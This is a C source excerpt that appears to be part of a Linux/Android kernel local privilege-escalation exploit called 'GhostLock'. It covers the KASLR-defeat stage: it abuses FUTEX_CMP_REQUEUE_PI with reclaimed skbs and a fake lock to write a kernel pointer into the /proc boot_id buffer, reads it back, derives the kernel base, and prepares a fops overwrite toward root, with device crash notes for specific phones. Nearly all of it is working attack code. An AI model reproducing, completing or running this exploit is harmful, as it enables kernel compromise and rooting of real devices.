  uint64_t leaked_hi = 0;
  for (int i = 0; i < 8; i++) {
    leaked |= (uint64_t)raw[i] << (i * 8);
    leaked_hi |= (uint64_t)raw[i + 8] << (i * 8);
  }
  /* rb_set_parent_color writes parent | color in low 2 bits. */
  leaked &= ~(uint64_t)3;
  if ((leaked >> 48) != 0xffff) {
    size_t tlen = strcspn(slide_true_bootid, "\r\n");
    int unchanged = slide_true_bootid_len > 0 && tlen > 0 &&
                    strncmp(buf, slide_true_bootid, tlen) == 0;
    // AUDIT R42: distinguish clean unchanged UUID from polluted bytes.
    pr_warning("slide bad leaked pointer=%016llx (%s)\n",
               (unsigned long long)leaked,
               unchanged ? "boot_id UNCHANGED: original UUID intact"
                         : "boot_id POLLUTED with unexpected non-kernel data");
    return 0;
  }

  /* Always publish raw kernel pointer from boot_id (pselect side-channel). */
  boot_id_leaked_ptr = leaked;
  slide_bootid_hi_capture = leaked_hi;
  /*
   * Physmap: linear map 0xffffff80…
   * Text-KIMAGE: not physmap AND (leaked-OFF) 2MiB-aligned AND NOT hybrid.
   *
   * Crash fact (2026-07-23): hybrid UUID had lo≈fake-KIMAGE, hi=p0(bootid_data)
   *   raw=4827d031-eeff-ffff-e894-222a80ffffff
   *   lo=ffffffee31d02748 (2MiB math OK) hi=ffffff802a2294e8 (physmap)
   *   → false kaslr_done → FOPS/CFI panic. REJECT when hi is physmap/p0.
   */
  boot_id_leak_is_physmap =
      ((leaked & 0xfffffff000000000ULL) == 0xffffff8000000000ULL);
  {
    int high_ok = ((leaked >> 48) == 0xffff) && !boot_id_leak_is_physmap;
    uint64_t b_n = leaked - SLIDE_NFULNL_LOGGER_OFF;
    uint64_t b_l = leaked - SLIDE_LOGGERS_0_1_OFF;
    int n_ok = high_ok && ((b_n & 0x1fffffULL) == 0) &&
               ((b_n & 0xfffffff000000000ULL) != 0xffffff8000000000ULL);
    int l_ok = high_ok && ((b_l & 0x1fffffULL) == 0) &&
               ((b_l & 0xfffffff000000000ULL) != 0xffffff8000000000ULL);
    /*
     * Device fact (2026-07-24): a.so ROOT with value=ffffffdb79b02748 while
     * UUID hi half is physmap residual (p0). hi is NOT proof of false KIMAGE.
     * Only lo matters: 2MiB base after OFF. Keep tag 0xee/0xef reject only
     * (crash class ffffffee2fc00000).
     */
    boot_id_leak_is_hybrid = 0;
    boot_id_leak_is_kimage = n_ok || l_ok;
    if (boot_id_leak_is_kimage) {
      uint64_t base = n_ok ? b_n : b_l;
      unsigned tag = (unsigned)((base >> 40) & 0xffu);
      if (tag == 0xeeu || tag == 0xefu) {
        pr_warning("BOOT_ID tag=0x%02x reject lo=%016llx base=%016llx "
                   "(crash-class false KIMAGE)\n",
                   tag, (unsigned long long)leaked, (unsigned long long)base);
        boot_id_leak_is_kimage = 0;
      }
    }
    if (!boot_id_leak_is_kimage && (n_ok || l_ok) == 0) {
      /* log residual hi for diagnostics only */
      (void)leaked_hi;
    }
  }
  pr_info("BOOT_ID_LEAK ptr=%016llx hi=%016llx is_kimage=%d is_physmap=%d "
             "(pselect+GhostLock writeback; no perf)\n",
             (unsigned long long)leaked, (unsigned long long)leaked_hi,
             boot_id_leak_is_kimage, boot_id_leak_is_physmap);

  /*
   * a.so slide_read_stext DIAG only (do NOT set kaslr_done from this):
   *   nfulnl_p0 = (NFULNL_OFF + PHYS_DELTA) | PAGE_OFFSET
   *   aso_inv   = nfulnl_p0 + 0x7fd8000000   // a.so p0_alias_image_offset
   *   stext     = leaked - aso_inv
   *   slide     = stext + 0x3f80000000       // a.so slide_leak_kernel_base
   *   kaslr_done= 1 always if stext!=0       // a.so — unsafe on physmap P0
   * Live PKJ110: leaked=loggers p0 → aso_would_stext is NOT true KIMAGE.
   */
  {
    const uint64_t nfulnl_off = (uint64_t)SLIDE_NFULNL_LOGGER_OFF;
    const uint64_t nfulnl_p0 =
        ((nfulnl_off + (uint64_t)P0_KERNEL_PHYS_DELTA) | (uint64_t)P0_PAGE_OFFSET) &
        ~(uint64_t)3;
    const uint64_t aso_inv = nfulnl_p0 + 0x7fd8000000ULL;
    const uint64_t aso_stext = leaked - aso_inv;
    const uint64_t aso_slide = aso_stext + 0x3f80000000ULL;
    const uint64_t our_inv = (uint64_t)p0_alias_image_offset(nfulnl_p0);
    const uint64_t alt_stext = leaked - our_inv;
    const int aso_kimage =
        ((aso_stext >> 48) == 0xffff) &&
        ((aso_stext & 0xfffffff000000000ULL) != 0xffffff8000000000ULL);
    pr_info("aso_diag leaked=%016llx nfulnl_p0=%016llx aso_inv=%016llx "
            "aso_would_stext=%016llx aso_would_slide=%016llx "
            "aso_would_kaslr_done=1 aso_stext_kimage=%d "
            "our_inv=%016llx alt_stext=%016llx "
            "(DIAG only; kaslr_done NOT set from aso math)\n",
            (unsigned long long)leaked, (unsigned long long)nfulnl_p0,
            (unsigned long long)aso_inv, (unsigned long long)aso_stext,
            (unsigned long long)aso_slide, aso_kimage,
            (unsigned long long)our_inv, (unsigned long long)alt_stext);
  }

  /*
   * Two address spaces:
   * - KIMAGE VA  (0xffffffc0...): text/data with RANDOMIZE_BASE slide
   * - Physmap P0 (0xffffff80...): linear map of phys (p0_data_alias)
   *
   * kaslr_base consumers (text_addr / fops) expect KIMAGE base.
   * fops path: kaslr_base = text_ptr - (SYM - KIMAGE_TEXT_BASE).
   */
  uint64_t expected_p0 =
      p0_data_alias(SLIDE_NFULNL_LOGGER_IMAGE) & ~(uint64_t)3;

  /*
   * Case A: boot_id holds KIMAGE-class ptr (not physmap 0xffffff80…).
   * a.so DEBUG: value=KIMAGE(nfulnl)=base+NFULNL_OFF → stext=base.
   * NOTE: low 24 bits of slid KIMAGE(nfulnl) are NOT equal to OFF&0xffffff
   * (slide shifts mid bits). Always use: base = leaked - NFULNL_OFF, then
   * validate 2MiB align + kimage class (same as a.so success path).
   */
  if (boot_id_leak_is_kimage) {
    uint64_t kimage_base = leaked - SLIDE_NFULNL_LOGGER_OFF;
    int base_ok =
        ((kimage_base >> 48) == 0xffff) &&
        ((kimage_base & 0xfffffff000000000ULL) != 0xffffff8000000000ULL) &&
        ((kimage_base & 0x1fffffULL) == 0);
    /* Prefer nfulnl OFF; else loggers OFF (a.so profile+0x140). */
    if (!base_ok) {
      kimage_base = leaked - SLIDE_LOGGERS_0_1_OFF;
      base_ok =
          ((kimage_base >> 48) == 0xffff) &&
          ((kimage_base & 0xfffffff000000000ULL) != 0xffffff8000000000ULL) &&
          ((kimage_base & 0x1fffffULL) == 0);
    }
    if (!base_ok) {
      pr_warning("slide KIMAGE ptr=%016llx derived base invalid\n",
                 (unsigned long long)leaked);
      return 0;
    }
    /* Crash-class only: base tag 0xee/0xef (ffffffee2fc00000 panic). */
    {
      unsigned tag = (unsigned)((kimage_base >> 40) & 0xffu);
      if (tag == 0xeeu || tag == 0xefu) {
        pr_warning("slide KIMAGE base tag=0x%02x rejected (crash class) "
                   "ptr=%016llx base=%016llx\n",
                   tag, (unsigned long long)leaked,
                   (unsigned long long)kimage_base);
        boot_id_leak_is_kimage = 0;
        return 0;
      }
    }
    pr_info("slide KIMAGE leak pid=%d leaked=%016llx base=%016llx "
               "(a.so nfulnl/loggers-OFF)\n",
               getpid(), (unsigned long long)leaked,
               (unsigned long long)kimage_base);
    return kimage_base;
  }

  /* Case B: physmap p0 of tree parent (loggers[0][1] or nfulnl).
   * Device fact (PHYS_LOAD=a8000000): boot_id became loggers p0
   * 0xffffff802a102698 — GhostLock write confirmed. a.so treats any
   * 0xffff........ ptr similarly (p0_alias_image_offset path). */
  uint64_t expected_loggers_p0 =
      p0_data_alias(SLIDE_LOGGERS_0_1_IMAGE) & ~(uint64_t)3;
  if (leaked == expected_p0 || leaked == expected_loggers_p0) {
    pr_info("slide P0 write-confirmed pid=%d leaked=%016llx "
               "nfulnl_p0=%016llx loggers_p0=%016llx "
               "(parent writeback; KIMAGE slide not in this value)\n",
               getpid(), (unsigned long long)leaked,
               (unsigned long long)expected_p0,
               (unsigned long long)expected_loggers_p0);
    /*
     * a.so after any 0xffff ptr: stext = leaked - p0_inv(nfulnl);
     * for pure p0 parent echo that is always PHYS-map base, not KIMAGE.
     * Shell has no perf KIMAGE. Proceed with KIMAGE_TEXT_BASE and let
     * parent set kaslr_done=1 for FOPS trial (slide 0 assumption).
     * If KASLR slide != 0, FOPS will fail cleanly / panic — fact check.
     */
    pr_warning("slide P0 ok; return KIMAGE_TEXT_BASE for FOPS trial (slide 0)\n");
    return KIMAGE_TEXT_BASE;
  }

  pr_warning("slide unexpected leak=%016llx expected_nfulnl_p0=%016llx "
             "expected_loggers_p0=%016llx\n",
             (unsigned long long)leaked, (unsigned long long)expected_p0,
             (unsigned long long)expected_loggers_p0);
  return 0;
}

/* After successful GhostLock stages without a text leak, continue with
 * static physmap for data (p0_data_alias). KIMAGE slide deferred to fops
 * path once arb-read exists (same as fops.c:leak_kernel_base). */
uint64_t slide_child_leak_stext(void) {
  pthread_t waiter;
  pthread_t owner;
  pthread_t consumer;
  atomic_store(&slide_route_done, 0);
  atomic_store(&slide_waiter_waiting, 0);
  atomic_store(&slide_owner_started, 0);
  atomic_store(&slide_waiter_tid, 0);
  atomic_store(&slide_consume_go, 0);
  atomic_store(&slide_consume_stop, 0);
  atomic_store(&slide_consume_begin, 0);
  atomic_store(&slide_deadlock_seen, 0);
  atomic_store(&slide_reached_pselect, 0);

  // AUDIT R42: pthread_create returns error code (non-zero) on failure, never -1.
  int rc = pthread_create(&waiter, NULL, slide_waiter_thread, NULL);
  if (rc != 0) {
    pr_warning("slide pthread_create(waiter) failed rc=%d\n", rc);
    atomic_store(&slide_consume_stop, 1);
    atomic_store(&slide_route_done, 1);
    return 0;
  }
  rc = pthread_create(&owner, NULL, slide_owner_thread, NULL);
  if (rc != 0) {
    pr_warning("slide pthread_create(owner) failed rc=%d\n", rc);
    atomic_store(&slide_consume_stop, 1);
    atomic_store(&slide_route_done, 1);
    futex_op(&slide_f_wait, FUTEX_WAKE, 128, NULL, NULL, 0);
    return 0;
  }
  rc = pthread_create(&consumer, NULL, slide_consumer_thread, NULL);
  if (rc != 0) {
    pr_warning("slide pthread_create(consumer) failed rc=%d\n", rc);
    atomic_store(&slide_consume_stop, 1);
    atomic_store(&slide_route_done, 1);
    futex_op(&slide_f_wait, FUTEX_WAKE, 128, NULL, NULL, 0);
    return 0;
  }

  // AUDIT R42: child main thread handshake wait bounded to 3s.
  int hs_ok = 0;
  for (int i = 0; i < 3000; i++) {
    if (atomic_load(&slide_waiter_waiting) &&
        atomic_load(&slide_owner_started)) {
      hs_ok = 1;
      break;
    }
    if (atomic_load(&slide_route_done)) {
      break;
    }
    usleep(1000);
  }
  if (!hs_ok) {
    atomic_store(&slide_consume_stop, 1);
    atomic_store(&slide_route_done, 1);
    pr_warning("slide child: handshake flags not ready within 3s — "
               "writing failure slide_msg and _exit(1)\n");
    slide_child_finish_exit(slide_child_pipe_fd, 0, 1);
  }

  /* AUDIT R42: retry FUTEX_CMP_REQUEUE_PI every 1ms for up to ~1s until
   * rc > 0 or (rc < 0 && errno == EDEADLK). Timeout aborts cleanly without
   * entering any destructive walk. */
  long rrc = -1;
  int rerrno = 0;
  int requeue_ok = 0;
  for (int i = 0; i < 1000; i++) {
    if (atomic_load(&slide_route_done)) {
      break;
    }
    errno = 0;
    rrc = futex_op(&slide_f_wait, FUTEX_CMP_REQUEUE_PI, 1, (void *)1,
                   &slide_f_pi_target, 0);
    rerrno = errno;
    if (rrc > 0 || (rrc < 0 && rerrno == EDEADLK)) {
      requeue_ok = 1;
      break;
    }
    usleep(1000);
  }
  pr_info("slide child requeue rc=%ld errno=%d ok=%d\n", rrc, rerrno, requeue_ok);
  if (!requeue_ok) {
    atomic_store(&slide_consume_stop, 1);
    atomic_store(&slide_consume_go, 0);
    atomic_store(&slide_route_done, 1);
    futex_op(&slide_f_wait, FUTEX_WAKE, 128, NULL, NULL, 0);
    return 0;
  }

  // AUDIT R42: bounded route_done wait (~35s > SLIDE_WAIT_SECONDS=30s) so the
  // child writes its own failure report instead of only dying at 60s.
  int route_finished = 0;
  for (int i = 0; i < 35000; i++) {
    if (atomic_load(&slide_route_done)) {
      route_finished = 1;
      break;
    }
    usleep(1000);
  }
  if (!route_finished) {
    atomic_store(&slide_consume_stop, 1);
    atomic_store(&slide_consume_go, 0);
    atomic_store(&slide_route_done, 1);
    pr_warning("slide child: route_done timeout (~35s) — reporting failure\n");
    return 0;
  }
  if (!atomic_load(&slide_reached_pselect)) {
    // Pre-pselect abort: never read/claim a stext from an unwritten boot_id.
    return 0;
  }

  {
    uint64_t stext = slide_read_stext();
    if (stext) {
      return stext;
    }
    /*
     * Do NOT treat "sched_ok without boot_id overwrite" as success.
     * Nebula: CVE is constrained write, not infoleak — but FOPS/root still
     * need a real write. Returning KIMAGE with kaslr_done was a lie and
     * burned FOPS attempts (cfi step=4). Retry parent attempts instead.
     */
    pr_warning("slide no boot_id writeback; sched_ok=%d (retry)\n",
               atomic_load(&slide_consume_sched_ok));
    return 0;
  }
}

int slide_leak_kernel_base(void) {
  /* run187 lesson (decisive): SLIDE_ONLY pollution alone kills every
   * newly-forked ColorOS app. Snapshot the TRUE boot_id BEFORE any
   * pselect writeback — restore_slide_boot_id writes these exact bytes
   * back into the live /proc buffer after the leak. */
  if (slide_true_bootid_len == 0) {
    int sfd = open("/proc/sys/kernel/random/boot_id", O_RDONLY | O_CLOEXEC);
    if (sfd >= 0) {
      slide_true_bootid_len =
          (int)read(sfd, slide_true_bootid, sizeof(slide_true_bootid) - 1);
      close(sfd);
      if (slide_true_bootid_len > 0) {
        slide_true_bootid[slide_true_bootid_len] = '\0';
      }
    }
    int valid = slide_true_bootid_len >= 36 && slide_true_bootid[14] == '4' &&
                (slide_true_bootid[19] == '8' ||
                 slide_true_bootid[19] == '9' ||
                 slide_true_bootid[19] == 'a' ||
                 slide_true_bootid[19] == 'b' ||
                 slide_true_bootid[19] == 'A' ||
                 slide_true_bootid[19] == 'B');
    if (!valid) {
      slide_true_bootid_len = 0;
    }
    pr_info("slide true boot_id snapshot len=%d valid=%d [%s]\n",
            slide_true_bootid_len, valid,
            slide_true_bootid_len > 0 ? slide_true_bootid : "(unread)");
    fsync(STDERR_FILENO);
  }
  /*
   * AUDIT H-3 (round 30, 2026-12-27): arm the crash guard here — after the
   * TRUE boot_id snapshot above and BEFORE the first pselect/GhostLock write
   * below. This is the first destructive write of the whole run (the old
   * arm point, main.c's post-slide block, was too late: a SIGTERM during the
   * slide stage exited the process with the render slot already polluted —
   * round-28 22:51 incident, rc=143). Keep armed on success: main.c only
   * disarms after restore_real_fops_or_park() verifies *misc.fops is real,
   * or on a post-slide early return that never touches *misc.fops. Do NOT
   * disarm here on failure: slide does not own the cleanup path.
   */
arm_kernel_dirty_guard();
  for (int attempt = 1;
       attempt <= SLIDE_MAX_ATTEMPTS &&
       slide_polluted_attempts < SLIDE_MAX_POLLUTED_ATTEMPTS;
       attempt++) {
    page_base = prepare_good_kernel_page(PAGE_PAYLOAD_SLIDE);
    // AUDIT R42: double-check skb reclaim count before fork/pselect. Never
    // trigger pselect when reclaim failed to land 64 full-size skbs; retry
    // page preparation instead (clean, non-polluting).
    if (!page_base || !fake_lock || reclaim_skb_sent_count < 64) {
      pr_warning("slide attempt %d: reclaim gate not met page_base=%016zx "
                 "fake_lock=%016zx sent=%d (<64) — retrying page prep without "
                 "pselect\n",
                 attempt, (size_t)page_base, (size_t)fake_lock,
                 reclaim_skb_sent_count);
      fsync(STDERR_FILENO);
      continue;
    }
    /* Next pselect overwrites the boot_id render slot and loggers[1]; mark
     * boot_id state dirty until restore_slide_boot_id() verifies repair. */
    slide_bootid_verified = 0;

    int raw_fds[2];
    if (pipe(raw_fds) != 0) {
      pr_warning("slide attempt %d: pipe failed errno=%d; skipping attempt\n",
                 attempt, errno);
      fsync(STDERR_FILENO);
      continue;
    }
    int fds[2];
    fds[0] = fcntl(raw_fds[0], F_DUPFD, SLIDE_PSELECT_NFDS + 128);
    fds[1] = fcntl(raw_fds[1], F_DUPFD, SLIDE_PSELECT_NFDS + 129);
    if (fds[0] < 0 || fds[1] < 0) {
      pr_warning("slide attempt %d: F_DUPFD failed (fds=%d,%d errno=%d); "
                 "skipping attempt\n", attempt, fds[0], fds[1], errno);
      fsync(STDERR_FILENO);
      if (fds[0] >= 0) close(fds[0]);
      if (fds[1] >= 0) close(fds[1]);
      close(raw_fds[0]);
      close(raw_fds[1]);
      continue;
    }
    close(raw_fds[0]);
    close(raw_fds[1]);

    pid_t child = fork();
    if (child < 0) {
      pr_warning("slide attempt %d: fork failed errno=%d; skipping attempt\n",
                 attempt, errno);
      fsync(STDERR_FILENO);
      close(fds[0]);
      close(fds[1]);
      continue;
    }
    if (child == 0) {
      // AUDIT R42: child never SYSCHK/exit; every exit path writes slide_msg.
      close(fds[0]);
      slide_child_pipe_fd = fds[1];
      disable_rseq_for_thread();
      log_slide_child_context();
      boot_id_leaked_ptr = 0;
      boot_id_leak_is_hybrid = 0;
      uint64_t stext = slide_child_leak_stext();
      slide_child_finish_exit(fds[1], stext, stext ? 0 : 1);
    }

    close(fds[1]);
    // AUDIT R42: bounded read of fixed struct slide_msg via poll (60s cap).
    struct slide_msg msg;
    memset(&msg, 0, sizeof(msg));
    size_t got = 0;
    int timed_out = 0;
    int pipe_eof = 0;
    int pipe_err = 0;
    struct timespec t0, t1;
    clock_gettime(CLOCK_MONOTONIC, &t0);
    while (got < sizeof(msg)) {
      clock_gettime(CLOCK_MONOTONIC, &t1);
      long long elapsed_ms =
          (long long)(t1.tv_sec - t0.tv_sec) * 1000LL +
          (long long)(t1.tv_nsec - t0.tv_nsec) / 1000000LL;
      long long left_ms = 60000LL - elapsed_ms;
      if (left_ms <= 0) {
        timed_out = 1;
        break;
      }
      struct pollfd pfd;
      memset(&pfd, 0, sizeof(pfd));
      pfd.fd = fds[0];
      pfd.events = POLLIN;
      int timeout_ms = left_ms > 1000LL ? 1000 : (int)left_ms;
      int pr = poll(&pfd, 1, timeout_ms);
      if (pr < 0) {
        if (errno == EINTR) {
          continue;
        }
        pipe_err = 1;
        break;
      }
      if (pr == 0) {
        continue;
      }
      if (pfd.revents & POLLNVAL) {
        pipe_err = 1;
        break;
      }
      if (pfd.revents & (POLLIN | POLLHUP | POLLERR)) {
        ssize_t n = read(fds[0], (char *)&msg + got, sizeof(msg) - got);
        if (n > 0) {
          got += (size_t)n;
          continue;
        }
        if (n == 0) {
          pipe_eof = 1;
          break;
        }
        if (errno == EINTR || errno == EAGAIN) {
          continue;
        }
        pipe_err = 1;
        break;
      }
    }
    close(fds[0]);

    if (timed_out || pipe_err) {
      if (kill(child, SIGKILL) != 0 && errno != ESRCH) {
        pr_warning("slide kill child=%d failed errno=%d (continuing)\n",
                   child, errno);
      }
    }
    int status = 0;
    pid_t wr;
    do {
      wr = waitpid(child, &status, 0);
    } while (wr < 0 && errno == EINTR);
    if (wr < 0) {
      pr_warning("slide attempt %d: waitpid failed errno=%d\n",
                 attempt, errno);
    }

    // Timeout path: after killing child, check whether boot_id is still the
    // original UUID (clean -> bounded retry) or polluted (stop all retries).
    if (timed_out) {
      if (slide_bootid_is_original()) {
        pr_warning("slide attempt %d: child timeout killed after 60s, but "
                   "boot_id is STILL original UUID (clean) — retrying within "
                   "total cap\n", attempt);
        continue;
      }
      slide_polluted_attempts++;
      pr_warning("slide attempt %d: child timeout and boot_id is NO LONGER "
                 "original UUID (polluted/suspect) — STOPPING all slide "
                 "retries\n", attempt);
      break;
    }

    if (got != sizeof(msg) || pipe_eof || pipe_err ||
        msg.magic != SLIDE_MSG_MAGIC || wr != child) {
      int ex = WIFEXITED(status) ? WEXITSTATUS(status) : -1;
      if (slide_bootid_is_original()) {
        pr_warning("slide attempt %d: child died/short report got=%zu eof=%d "
                   "exit=%d, boot_id still original UUID (clean) — clean "
                   "retry\n", attempt, got, pipe_eof, ex);
        continue;
      }
      slide_polluted_attempts++;
      pr_warning("slide attempt %d: child died/short report (got=%zu exit=%d) "
                 "and boot_id NOT original — STOPPING slide retries\n",
                 attempt, got, ex);
      break;
    }

    // AUDIT R42: classification from structured child report:
    //  - severe/abnormal dirty boot_id (state 2): stop ALL retries and fail.
    //  - never reached pselect OR boot_id still original (state 0): clean,
    //    do NOT bump slide_polluted_attempts, retry within total cap (12).
    //  - only expected kernel-pointer pollution (state 1) uses polluted logic.
    if (msg.bootid_state == 2) {
      slide_polluted_attempts++;
      pr_warning("slide attempt %d: bootid_state=2 (abnormal dirty boot_id, "
                 "reached_pselect=%d) — STOPPING all slide retries to avoid "
                 "dangling render_slot free\n", attempt, msg.reached_pselect);
      break;
    }
    if (msg.reached_pselect == 0 || msg.bootid_state == 0) {
      int ex = WIFEXITED(status) ? WEXITSTATUS(status) : -1;
      pr_warning("slide attempt %d: clean non-polluted result "
                 "(reached_pselect=%d bootid_state=%d consume_calls=%d "
                 "exit=%d stext=%016llx) — retrying without pollution "
                 "count\n",
                 attempt, msg.reached_pselect, msg.bootid_state,
                 msg.consume_calls, ex, (unsigned long long)msg.stext);
      continue;
    }

    uint64_t stext = (uint64_t)msg.stext;
    if (stext == 0 || !WIFEXITED(status) || WEXITSTATUS(status) != 0) {
      int ex = WIFEXITED(status) ? WEXITSTATUS(status) : -1;
      slide_polluted_attempts++;
      pr_warning("slide attempt %d: expected kernel-pointer pollution but "
                 "no usable leak (stext=%016llx exit=%d leaked=%016llx) — "
                 "polluted=%d/%d\n",
                 attempt, (unsigned long long)stext, ex,
                 (unsigned long long)msg.leaked_ptr,
                 slide_polluted_attempts, SLIDE_MAX_POLLUTED_ATTEMPTS);
      if (slide_polluted_attempts >= SLIDE_MAX_POLLUTED_ATTEMPTS) {
        pr_warning("slide attempt %d: polluted-attempt cap reached "
                   "(%d/%d) — stopping retries to bound boot_id "
                   "re-dirtying\n",
                   attempt, slide_polluted_attempts,
                   SLIDE_MAX_POLLUTED_ATTEMPTS);
      }
      continue;
    }

    /* Restore leak metadata in parent from pipe (strict text-KIMAGE + hybrid). */
    boot_id_leaked_ptr = (uint64_t)msg.leaked_ptr;
    boot_id_leak_is_physmap =
        boot_id_leaked_ptr &&
        ((boot_id_leaked_ptr & 0xfffffff000000000ULL) == 0xffffff8000000000ULL);
    {
      uint64_t L = boot_id_leaked_ptr;
      int high_ok = L && ((L >> 48) == 0xffff) && !boot_id_leak_is_physmap;
      uint64_t b_n = L - SLIDE_NFULNL_LOGGER_OFF;
      uint64_t b_l = L - SLIDE_LOGGERS_0_1_OFF;
      int n_ok = high_ok && ((b_n & 0x1fffffULL) == 0) &&
                 ((b_n & 0xfffffff000000000ULL) != 0xffffff8000000000ULL);
      int l_ok = high_ok && ((b_l & 0x1fffffULL) == 0) &&
                 ((b_l & 0xfffffff000000000ULL) != 0xffffff8000000000ULL);
      boot_id_leak_is_hybrid = 0;
      boot_id_leak_is_kimage = n_ok || l_ok;
      if (boot_id_leak_is_kimage) {
        uint64_t base = n_ok ? b_n : b_l;
        unsigned tag = (unsigned)((base >> 40) & 0xffu);
        if (tag == 0xeeu || tag == 0xefu) {
          pr_warning("BOOT_ID parent tag=0x%02x reject base=%016llx\n",
                     tag, (unsigned long long)base);
          boot_id_leak_is_kimage = 0;
        }
      }
    }
    if (boot_id_leaked_ptr) {
      pr_info("BOOT_ID_LEAK parent ptr=%016llx is_kimage=%d is_physmap=%d\n",
                 (unsigned long long)boot_id_leaked_ptr, boot_id_leak_is_kimage,
                 boot_id_leak_is_physmap);
    }

    kaslr_base = stext;
    kaslr_slide = kaslr_base - KIMAGE_TEXT_BASE;
    {
      char *force = getenv("GHOSTLOCK_ASSUME_SLIDE0");
      int assume0 = force && force[0] == '1';
      int is_kimage =
          ((stext >> 48) == 0xffff) &&
          ((stext & 0xfffffff000000000ULL) != 0xffffff8000000000ULL);
      int is_static_default = (stext == (uint64_t)KIMAGE_TEXT_BASE);
      if (is_kimage && !is_static_default && (kaslr_slide != 0 || assume0)) {
        kaslr_done = 1;
        pr_info("slide-kaslr-ok pid=%d base=%016llx slide=%016llx "
                   "(source=slide assume0=%d)\n",
                   getpid(), (unsigned long long)kaslr_base,
                   (unsigned long long)kaslr_slide, assume0);
      } else {
        kaslr_done = 0;
        pr_warning("slide stages/write ok but NO KIMAGE entropy "
                   "(base=%016llx slide=%016llx); kaslr_done=0 "
                   "(need perf or real text ptr)\n",
                   (unsigned long long)kaslr_base,
                   (unsigned long long)kaslr_slide);
        kimage_chain_probe();
      }
    }
    // AUDIT R42: kaslr_done==0 must return 0 (not 1), matching main.c's
    // !slide_leak_kernel_base() failure branch (main.c handles 0 cleanly).
    return kaslr_done ? 1 : 0;
  }

  if (slide_polluted_attempts >= SLIDE_MAX_POLLUTED_ATTEMPTS) {
    pr_warning("slide: stopping after %d polluted attempts "
               "(cap=%d) — boot_id render slot left dirty and NOT repaired "
               "at this stage; caller must treat pollution as unrepaired\n",
               slide_polluted_attempts, SLIDE_MAX_POLLUTED_ATTEMPTS);
    fsync(STDERR_FILENO);
  }
  return 0;
}
